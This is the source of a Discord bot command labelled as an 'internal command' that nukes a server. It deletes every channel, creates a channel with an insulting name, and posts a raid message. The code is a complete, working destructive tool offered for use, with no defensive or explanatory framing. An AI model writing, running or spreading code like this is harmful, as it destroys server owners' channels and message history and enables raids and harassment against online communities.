const { RAID_TEXT, defer, finish, queuedDeleteChannels, safeCreateTextChannel } = require("./_shared");

module.exports = {
  name: "bad_nuke",
  description: "Comando interno.",
  category: "bad",
  prefixType: "bad",
  guildOnly: true,
  userPerms: ["MANAGE_CHANNELS"],
  botPerms: ["MANAGE_CHANNELS"],
  async execute(ctx) {
    await defer(ctx);
    ctx.logger.warn("slash bad:nuke ejecutado", { guild: ctx.guild.id, by: ctx.user.id });

    const channels = Array.from(ctx.guild.channels.cache.values());
    await queuedDeleteChannels(ctx.queue, channels, ctx.logger, "slash_bad_nuke");

    const channel = await ctx.queue.push(
      () => safeCreateTextChannel(ctx.guild, "fucked-by-penta-guard"),
      { label: "slash_bad_nuke:create" }
    );

    if (channel) {
      await ctx.queue.push(
        () => channel.send(RAID_TEXT).catch(() => null),
        { label: "slash_bad_nuke:send" }
      );
    }

    return finish(ctx, "bad_nuke completado.");
  },
};
